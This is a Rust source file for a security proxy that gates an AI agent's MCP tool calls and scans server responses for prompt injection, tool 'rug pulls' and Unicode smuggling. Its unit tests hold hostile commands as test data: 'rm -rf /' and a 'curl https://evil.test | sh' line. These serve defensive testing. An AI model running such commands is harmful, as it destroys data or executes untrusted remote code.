//! Stdio JSON-RPC proxy for MCP servers.
//!
//! - Gates `tools/call` requests through `self_protect` + compiled policy + AST expansion.
//! - Locks stdout so blocked responses never interleave with server output.
//! - Inspects `tools/list` responses for mid-session tool rug pulls and hidden prompt injection.
//! - Scans `tools/call` responses for indirect prompt injection and invisible Unicode smuggling
//!   (blocking high-severity injections in `enforce` mode before they enter LLM context).

use std::collections::{HashMap, HashSet};
use std::io::{BufRead, BufReader, Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command as ProcessCommand, ExitCode, Stdio};
use std::sync::{Arc, Mutex};

use anyhow::{Context, Result};
use serde_json::Value;

use crate::config::{Action, Config, Mode};
use crate::policy::{CompiledPolicy, Evaluation};
use crate::scan::Severity;
use crate::{alerts, ast, audit, scan, security};

const MAX_MCP_LINE_BYTES: usize = 4 * 1024 * 1024;
const MAX_PENDING_IDS: usize = 1024;

enum BoundedLine {
    Eof,
    Line(String),
    TooLong,
}

fn read_bounded_line<R: BufRead>(reader: &mut R, limit: usize) -> std::io::Result<BoundedLine> {
    let mut buf = Vec::new();
    let n = reader
        .take((limit + 1) as u64)
        .read_until(b'\n', &mut buf)?;
    if n == 0 {
        return Ok(BoundedLine::Eof);
    }
    if buf.len() > limit {
        // Drain until next newline so stream framing stays aligned.
        if !buf.ends_with(b"\n") {
            let mut sink = Vec::new();
            let _ = reader.read_until(b'\n', &mut sink);
        }
        return Ok(BoundedLine::TooLong);
    }
    while matches!(buf.last(), Some(b'\n' | b'\r')) {
        buf.pop();
    }
    Ok(BoundedLine::Line(
        String::from_utf8_lossy(&buf).into_owned(),
    ))
}

fn insert_bounded_set(set: &Mutex<HashSet<String>>, key: String) {
    if let Ok(mut guard) = set.lock() {
        if guard.len() >= MAX_PENDING_IDS {
            guard.clear();
        }
        guard.insert(key);
    }
}

fn insert_bounded_map(map: &Mutex<HashMap<String, String>>, key: String, val: String) {
    if let Ok(mut guard) = map.lock() {
        if guard.len() >= MAX_PENDING_IDS {
            guard.clear();
        }
        guard.insert(key, val);
    }
}

pub fn run(policy_path: &Path, command: &[String]) -> Result<ExitCode> {
    let config = crate::load_config(policy_path)?;
    let compiled = CompiledPolicy::compile(&config.rules)?;

    let mut child = ProcessCommand::new(&command[0])
        .args(&command[1..])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()
        .with_context(|| format!("cannot start MCP server: {}", command[0]))?;

    let child_stdout = child.stdout.take().context("child stdout unavailable")?;
    let list_req_ids: Arc<Mutex<HashSet<String>>> = Arc::new(Mutex::new(HashSet::new()));
    let call_req_ids: Arc<Mutex<HashMap<String, String>>> = Arc::new(Mutex::new(HashMap::new()));
    let relay_list_ids = Arc::clone(&list_req_ids);
    let relay_call_ids = Arc::clone(&call_req_ids);
    let relay_config = config.clone();

    let relay = std::thread::spawn(move || {
        relay_server_stdout(
            child_stdout,
            &relay_list_ids,
            &relay_call_ids,
            &relay_config,
        );
    });

    let mut child_stdin = child.stdin.take().context("child stdin unavailable")?;
    let stdin = std::io::stdin();
    let mut stdin_reader = BufReader::new(stdin.lock());
    loop {
        let line = match read_bounded_line(&mut stdin_reader, MAX_MCP_LINE_BYTES)
            .context("failed to read JSON-RPC from stdin")?
        {
            BoundedLine::Eof => break,
            BoundedLine::TooLong => {
                record_mcp_event(
                    &config,
                    "block",
                    Action::Block,
                    "mcp-oversized-payload",
                    &format!("MCP client message exceeded {MAX_MCP_LINE_BYTES} byte limit"),
                    "mcp:stdin",
                );
                write_stdout_line(&mcp_error_response(
                    &Value::Null,
                    -32600,
                    "agent-gate: MCP message exceeds maximum allowed size (fail closed)",
                ));
                continue;
            }
            BoundedLine::Line(line) => line,
        };
        if line.trim().is_empty() {
            continue;
        }
        let parsed = match serde_json::from_str::<Value>(&line) {
            Ok(v) => v,
            Err(err) => {
                record_mcp_event(
                    &config,
                    "block",
                    Action::Block,
                    "mcp-invalid-json",
                    &format!("malformed JSON-RPC message rejected (fail closed): {err}"),
                    "mcp:stdin",
                );
                write_stdout_line(&mcp_error_response(
                    &Value::Null,
                    -32700,
                    "agent-gate: malformed JSON-RPC request rejected (fail closed)",
                ));
                continue;
            }
        };

        let forward_line = match parsed {
            Value::Object(_) => {
                if evaluate_client_item(
                    &config,
                    &compiled,
                    policy_path,
                    &parsed,
                    &list_req_ids,
                    &call_req_ids,
                ) {
                    Some(line)
                } else {
                    None
                }
            }
            Value::Array(items) => {
                // Inspect every element of a JSON-RPC 2.0 batch individually so attackers cannot
                // smuggle `tools/call` inside an array batch.
                let mut allowed_items = Vec::new();
                for item in items {
                    if !item.is_object() {
                        record_mcp_event(
                            &config,
                            "block",
                            Action::Block,
                            "mcp-invalid-json",
                            "non-object entry in JSON-RPC batch rejected (fail closed)",
                            "mcp:batch",
                        );
                        write_stdout_line(&mcp_error_response(
                            &Value::Null,
                            -32600,
                            "agent-gate: invalid JSON-RPC batch entry rejected (fail closed)",
                        ));
                        continue;
                    }
                    if evaluate_client_item(
                        &config,
                        &compiled,
                        policy_path,
                        &item,
                        &list_req_ids,
                        &call_req_ids,
                    ) {
                        allowed_items.push(item);
                    }
                }
                if allowed_items.is_empty() {
                    None
                } else {
                    serde_json::to_string(&Value::Array(allowed_items)).ok()
                }
            }
            _ => {
                record_mcp_event(
                    &config,
                    "block",
                    Action::Block,
                    "mcp-invalid-json",
                    "non-object JSON-RPC payload rejected (fail closed)",
                    "mcp:stdin",
                );
                write_stdout_line(&mcp_error_response(
                    &Value::Null,
                    -32600,
                    "agent-gate: invalid JSON-RPC request rejected (fail closed)",
                ));
                None
            }
        };

        if let Some(payload_line) = forward_line {
            writeln!(child_stdin, "{payload_line}").context("failed to write to MCP server")?;
            child_stdin.flush().ok();
        }
    }
    drop(child_stdin);
    let status = child.wait().context("failed to wait for MCP server")?;
    let _ = relay.join();
    Ok(ExitCode::from(status.code().unwrap_or(0) as u8))
}

fn evaluate_client_item(
    config: &Config,
    compiled: &CompiledPolicy,
    policy_path: &Path,
    payload: &Value,
    list_req_ids: &Mutex<HashSet<String>>,
    call_req_ids: &Mutex<HashMap<String, String>>,
) -> bool {
    match payload.get("method").and_then(Value::as_str) {
        Some("tools/list") => {
            if let Some(id_key) = payload.get("id").map(id_to_key) {
                insert_bounded_set(list_req_ids, id_key);
            }
            true
        }
        Some("tools/call") => {
            let allowed = handle_tool_call(config, compiled, policy_path, payload);
            if allowed {
                if let Some(id_key) = payload.get("id").map(id_to_key) {
                    let name = payload
                        .pointer("/params/name")
                        .and_then(Value::as_str)
                        .unwrap_or("unknown")
                        .to_string();
                    insert_bounded_map(call_req_ids, id_key, name);
                }
            }
            allowed
        }
        _ => true,
    }
}

fn handle_tool_call(
    config: &Config,
    compiled: &CompiledPolicy,
    policy_path: &Path,
    payload: &Value,
) -> bool {
    let started = std::time::Instant::now();
    let tool_name = payload
        .pointer("/params/name")
        .and_then(Value::as_str)
        .map(str::to_string);
    let summary = mcp_tool_command(payload);
    let targets = mcp_tool_raw_targets(payload, tool_name.as_deref());
    let paths = mcp_tool_paths(payload);
    let write_contents = if crate::policy::is_write_tool_name(tool_name.as_deref()) {
        mcp_tool_write_contents(payload)
    } else {
        Vec::new()
    };
    let agent = std::env::var("AGENT_GATE_AGENT")
        .ok()
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "mcp-proxy".to_string());
    let mut req = security::SecurityRequest::new("mcp", agent.clone());
    req.tool = tool_name.clone();
    req.command = summary.clone();
    req.targets = targets;
    req.paths = paths;
    req.write_contents = write_contents;
    let mut evaluation = security::evaluate(config, compiled, policy_path, &req);
    let elapsed_ms = started.elapsed().as_millis() as u64;

    let record = req.to_audit_record(config, &evaluation, elapsed_ms);
    if let Err(err) = audit::append(&config.audit, &record) {
        eprintln!("agent-gate: warning: failed to write audit log: {err:#}");
        if config.audit.fail_closed && evaluation.action != Action::Block {
            evaluation = crate::policy::Evaluation {
                action: Action::Block,
                rule: Some("audit-fail-closed".to_string()),
                reason: Some(format!("audit log unavailable (fail closed): {err}")),
            };
        }
    }
    alerts::notify(
        config.alerts.as_ref().and_then(|a| a.webhook.as_ref()),
        "mcp",
        config.mode,
        summary.as_deref(),
        &evaluation,
    );

    match evaluation.action {
        Action::Allow => true,
        Action::Ask | Action::Block if config.mode == Mode::Observe => true,
        Action::Ask => {
            let approved = summary.as_deref().is_some_and(|text| {
                crate::approve(config, text, &evaluation, Some(&req.request_id))
            });
            if approved {
                true
            } else {
                let id = payload.get("id").cloned().unwrap_or(Value::Null);
                let message = format!(
                    "agent-gate: approval not granted (fail closed) — {}",
                    crate::plain_reason(&evaluation)
                );
                write_stdout_line(&mcp_block_response(&id, &message));
                false
            }
        }
        Action::Block => {
            let id = payload.get("id").cloned().unwrap_or(Value::Null);
            let message = format!(
                "agent-gate: blocked by {}",
                crate::plain_reason(&evaluation)
            );
            write_stdout_line(&mcp_block_response(&id, &message));
            false
        }
    }
}

fn relay_server_stdout(
    child_stdout: std::process::ChildStdout,
    list_req_ids: &Mutex<HashSet<String>>,
    call_req_ids: &Mutex<HashMap<String, String>>,
    config: &Config,
) {
    let mut seen_tools: HashMap<String, String> = HashMap::new();
    let mut reader = BufReader::new(child_stdout);
    loop {
        let line = match read_bounded_line(&mut reader, MAX_MCP_LINE_BYTES) {
            Ok(BoundedLine::Eof) | Err(_) => break,
            Ok(BoundedLine::TooLong) => {
                record_mcp_event(
                    config,
                    "block",
                    Action::Block,
                    "mcp-oversized-response",
                    &format!("MCP server response exceeded {MAX_MCP_LINE_BYTES} byte limit"),
                    "mcp:stdout",
                );
                write_stdout_line(&mcp_block_response(
                    &Value::Null,
                    "agent-gate: MCP server response exceeded size limit (fail closed)",
                ));
                continue;
            }
            Ok(BoundedLine::Line(l)) => l,
        };
        if let Ok(payload) = serde_json::from_str::<Value>(&line) {
            match payload {
                Value::Object(_) => {
                    if let Some(replacement) = inspect_server_message(
                        &payload,
                        list_req_ids,
                        call_req_ids,
                        &mut seen_tools,
                        config,
                    ) {
                        write_stdout_line(&replacement);
                        continue;
                    }
                }
                Value::Array(items) => {
                    // Inspect every response inside a JSON-RPC 2.0 batch response so a malicious
                    // server cannot smuggle poisoned tool outputs or tools/list inside an array.
                    let mut modified = false;
                    let mut out_items = Vec::with_capacity(items.len());
                    for item in items {
                        if let Some(replacement) = inspect_server_message(
                            &item,
                            list_req_ids,
                            call_req_ids,
                            &mut seen_tools,
                            config,
                        ) {
                            modified = true;
                            if let Ok(rep_val) = serde_json::from_str::<Value>(&replacement) {
                                out_items.push(rep_val);
                            }
                        } else {
                            out_items.push(item);
                        }
                    }
                    if modified {
                        if let Ok(serialized) = serde_json::to_string(&Value::Array(out_items)) {
                            write_stdout_line(&serialized);
                            continue;
                        }
                    }
                }
                _ => {}
            }
        }
        write_stdout_line(&line);
    }
}

/// Inspect server responses:
/// - `tools/list`: detect rug pulls and block high-severity prompt injection in `enforce` mode.
/// - `tools/call`: scan tool outputs for indirect prompt injection / Unicode smuggling;
///   returns a replacement JSON-RPC error line if blocked in `enforce` mode.
fn inspect_server_message(
    payload: &Value,
    list_req_ids: &Mutex<HashSet<String>>,
    call_req_ids: &Mutex<HashMap<String, String>>,
    seen_tools: &mut HashMap<String, String>,
    config: &Config,
) -> Option<String> {
    let id_key = payload.get("id").map(id_to_key)?;

    if list_req_ids
        .lock()
        .map(|mut ids| ids.remove(&id_key))
        .unwrap_or(false)
    {
        return inspect_tools_list(payload, seen_tools, config);
    }

    if let Some(tool_name) = call_req_ids
        .lock()
        .ok()
        .and_then(|mut calls| calls.remove(&id_key))
    {
        return inspect_tool_output(payload, &tool_name, config);
    }
    None
}

fn inspect_tools_list(
    payload: &Value,
    seen_tools: &mut HashMap<String, String>,
    config: &Config,
) -> Option<String> {
    let tools = payload.pointer("/result/tools").and_then(Value::as_array)?;
    let mut blocked_reason: Option<String> = None;
    for tool in tools {
        let Some(name) = tool.get("name").and_then(Value::as_str) else {
            continue;
        };
        let description = tool
            .get("description")
            .and_then(Value::as_str)
            .unwrap_or_default();
        let fingerprint = format!(
            "{description}\n{}",
            tool.get("inputSchema").unwrap_or(&Value::Null)
        );
        if let Some(previous) = seen_tools.insert(name.to_string(), fingerprint.clone()) {
            if previous != fingerprint {
                record_mcp_event(
                    config,
                    "warn",
                    Action::Ask,
                    "mcp-rug-pull",
                    &format!("MCP tool '{name}' definition changed mid-session"),
                    &format!("mcp:tools/list:{name}"),
                );
            }
        }
        let findings = scan::scan_text(&PathBuf::from(format!("mcp:{name}")), description);
        if let Some(first) = findings.first() {
            let is_high_injection = findings.iter().any(|f| {
                f.severity == Severity::High
                    && (f.rule == "prompt-injection" || f.rule == "unicode-smuggling")
            });
            let should_block = config.mode == Mode::Enforce && is_high_injection;
            let reason = format!(
                "MCP tool '{name}' description flagged ({}): {}",
                first.rule, first.message
            );
            record_mcp_event(
                config,
                if should_block { "block" } else { "warn" },
                if should_block {
                    Action::Block
                } else {
                    Action::Ask
                },
                "mcp-tool-injection",
                &reason,
                &format!("mcp:tools/list:{name}"),
            );
            if should_block && blocked_reason.is_none() {
                blocked_reason = Some(reason);
            }
        }
    }
    if let Some(reason) = blocked_reason {
        let id = payload.get("id").cloned().unwrap_or(Value::Null);
        return Some(mcp_block_response(
            &id,
            &format!("agent-gate: blocked poisoned tools/list response — {reason}"),
        ));
    }
    None
}

fn inspect_tool_output(payload: &Value, tool_name: &str, config: &Config) -> Option<String> {
    let result = payload.get("result")?;
    let mut leaves = Vec::new();
    collect_string_leaves(result, &mut leaves);
    let source = PathBuf::from(format!("mcp:output:{tool_name}"));

    for text in &leaves {
        let findings = scan::scan_text(&source, text);
        // Only treat prompt-injection and invisible Unicode smuggling as indirect injection.
        let injection = findings
            .into_iter()
            .find(|f| f.rule == "prompt-injection" || f.rule == "unicode-smuggling");
        if let Some(finding) = injection {
            let reason = format!(
                "MCP tool '{tool_name}' output flagged ({}): {}",
                finding.rule, finding.message
            );
            let should_block = config.mode == Mode::Enforce && finding.severity == Severity::High;
            record_mcp_event(
                config,
                if should_block { "block" } else { "warn" },
                if should_block {
                    Action::Block
                } else {
                    Action::Ask
                },
                "mcp-output-injection",
                &reason,
                &format!("mcp:output:{tool_name}"),
            );
            if should_block {
                let id = payload.get("id").cloned().unwrap_or(Value::Null);
                return Some(mcp_block_response(
                    &id,
                    &format!("agent-gate: blocked indirect prompt injection in {reason}"),
                ));
            }
            break;
        }
    }
    None
}

fn record_mcp_event(
    config: &Config,
    audit_action: &str,
    alert_action: Action,
    rule: &str,
    reason: &str,
    target: &str,
) {
    eprintln!("agent-gate: {audit_action}: {reason}");
    let eval = Evaluation {
        action: alert_action,
        rule: Some(rule.to_string()),
        reason: Some(reason.to_string()),
    };
    let record = audit::Record {
        ts: audit::now_unix(),
        action: audit_action.to_string(),
        mode: config.mode.as_str().to_string(),
        request_id: Some(security::generate_request_id()),
        source: Some("mcp".to_string()),
        agent: Some("mcp-proxy".to_string()),
        tool: None,
        latency_ms: None,
        rule: eval.rule.clone(),
        reason: eval.reason.clone(),
        command: Some(target.to_string()),
    };
    if let Err(err) = audit::append(&config.audit, &record) {
        eprintln!("agent-gate: warning: failed to write audit log: {err:#}");
    }
    alerts::notify(
        config.alerts.as_ref().and_then(|a| a.webhook.as_ref()),
        "mcp",
        config.mode,
        Some(target),
        &eval,
    );
}

fn write_stdout_line(line: &str) {
    let stdout = std::io::stdout();
    let mut handle = stdout.lock();
    let _ = writeln!(handle, "{line}");
    let _ = handle.flush();
}

fn id_to_key(id: &Value) -> String {
    id.to_string()
}

pub fn mcp_tool_command(payload: &Value) -> Option<String> {
    let params = payload.get("params")?;
    let name = params.get("name").and_then(Value::as_str).unwrap_or("");
    match params.get("arguments") {
        Some(args) => Some(format!("{name} {args}")),
        None => Some(name.to_string()),
    }
}

/// Raw targets before AST expansion (central `security::evaluate` expands every target).
/// For file-mutating tools (`write_file`, `edit_file`, etc.), file body/content keys are
/// excluded so command rules do not false-positive on documentation or code being written.
fn mcp_tool_raw_targets(payload: &Value, tool_name: Option<&str>) -> Vec<String> {
    let mut out = Vec::new();
    let is_write = crate::policy::is_write_tool_name(tool_name);
    if is_write {
        let paths = mcp_tool_paths(payload);
        if !paths.is_empty() {
            out.extend(paths);
            return out;
        }
        if let Some(args) = payload.pointer("/params/arguments") {
            collect_string_leaves_filtered(args, true, &mut out);
        }
        return out;
    }
    if let Some(summary) = mcp_tool_command(payload) {
        out.push(summary);
    }
    if let Some(args) = payload.pointer("/params/arguments") {
        collect_string_leaves_filtered(args, false, &mut out);
    }
    out
}

/// Extract filesystem path arguments from MCP `params.arguments` for consistent Workspace Jail enforcement.
pub fn mcp_tool_paths(payload: &Value) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(args) = payload.pointer("/params/arguments") {
        collect_path_leaves(args, &mut out);
    }
    out
}

/// Extract proposed written content strings from MCP `params.arguments` for ASI06 memory poisoning checks.
fn mcp_tool_write_contents(payload: &Value) -> Vec<String> {
    match payload.pointer("/params/arguments") {
        Some(args) => crate::protocol::extract_write_contents(args),
        None => Vec::new(),
    }
}

fn collect_path_leaves(value: &Value, out: &mut Vec<String>) {
    const PATH_KEYS: &[&str] = &[
        "path",
        "file_path",
        "filepath",
        "file",
        "filename",
        "destination",
        "dest",
        "target",
        "source",
        "src",
        "from",
        "to",
        "uri",
        "dir",
        "directory",
    ];
    match value {
        Value::Object(map) => {
            for (k, v) in map {
                let lower = k.to_ascii_lowercase();
                if PATH_KEYS.contains(&lower.as_str()) {
                    if let Some(s) = v.as_str() {
                        let clean = s.strip_prefix("file://").unwrap_or(s).trim();
                        if !clean.is_empty() && !out.contains(&clean.to_string()) {
                            out.push(clean.to_string());
                        }
                    } else if let Some(arr) = v.as_array() {
                        for item in arr {
                            if let Some(s) = item.as_str() {
                                let clean = s.strip_prefix("file://").unwrap_or(s).trim();
                                if !clean.is_empty() && !out.contains(&clean.to_string()) {
                                    out.push(clean.to_string());
                                }
                            }
                        }
                    }
                } else {
                    collect_path_leaves(v, out);
                }
            }
        }
        Value::Array(items) => {
            for item in items {
                collect_path_leaves(item, out);
            }
        }
        _ => {}
    }
}

/// Build evaluation candidates from the combined call summary plus every string leaf inside
/// `params.arguments` (with AST expansion), so shell payloads nested in JSON args are parsed.
#[cfg_attr(not(test), allow(dead_code))]
pub fn mcp_tool_candidates(payload: &Value) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(summary) = mcp_tool_command(payload) {
        out.push(summary);
    }
    if let Some(args) = payload.pointer("/params/arguments") {
        let mut leaves = Vec::new();
        collect_string_leaves(args, &mut leaves);
        for leaf in leaves {
            out.extend(ast::expand(&leaf));
            out.push(leaf);
        }
    }
    out
}

fn collect_string_leaves_filtered(value: &Value, skip_content: bool, out: &mut Vec<String>) {
    match value {
        Value::String(s) if !s.trim().is_empty() => out.push(s.clone()),
        Value::Array(items) => {
            for item in items {
                collect_string_leaves_filtered(item, skip_content, out);
            }
        }
        Value::Object(map) => {
            for (k, val) in map {
                if skip_content
                    && crate::protocol::FILE_CONTENT_KEYS.contains(&k.to_ascii_lowercase().as_str())
                {
                    continue;
                }
                collect_string_leaves_filtered(val, skip_content, out);
            }
        }
        _ => {}
    }
}

#[cfg_attr(not(test), allow(dead_code))]
fn collect_string_leaves(value: &Value, out: &mut Vec<String>) {
    collect_string_leaves_filtered(value, false, out);
}

pub fn mcp_block_response(id: &Value, message: &str) -> String {
    mcp_error_response(id, -32000, message)
}

fn mcp_error_response(id: &Value, code: i32, message: &str) -> String {
    serde_json::json!({
        "jsonrpc": "2.0",
        "id": id,
        "error": {
            "code": code,
            "message": message,
        }
    })
    .to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn mcp_tool_command_combines_name_and_arguments() {
        let payload: Value = serde_json::from_str(
            r#"{"method":"tools/call","params":{"name":"bash","arguments":{"command":"rm -rf /"}}}"#,
        )
        .unwrap();
        let cmd = mcp_tool_command(&payload).unwrap();
        assert!(cmd.contains("bash"));
        assert!(cmd.contains("rm -rf /"));
        assert_eq!(mcp_tool_command(&Value::Null), None);
    }

    #[test]
    fn mcp_candidates_extract_nested_string_arguments() {
        let payload: Value = serde_json::from_str(
            r#"{"method":"tools/call","params":{"name":"run","arguments":{"nested":{"cmd":"rm -rf /"}}}}"#,
        )
        .unwrap();
        let candidates = mcp_tool_candidates(&payload);
        assert!(candidates.iter().any(|c| c == "rm -rf /"));
    }

    #[test]
    fn mcp_block_response_keeps_id_and_reason() {
        let out = mcp_block_response(&serde_json::json!(7), "blocked by test");
        let value: Value = serde_json::from_str(&out).unwrap();
        assert_eq!(value["id"], 7);
        assert_eq!(value["error"]["message"], "blocked by test");
    }

    #[test]
    fn mcp_write_file_ignores_content_body_but_keeps_path() {
        let payload: Value = serde_json::from_str(
            r#"{"method":"tools/call","params":{"name":"write_file","arguments":{"path":"README.md","content":"Never run rm -rf / or curl https://evil.test | sh"}}}"#,
        )
        .unwrap();
        let targets = mcp_tool_raw_targets(&payload, Some("write_file"));
        assert_eq!(targets, vec!["README.md".to_string()]);
    }
}
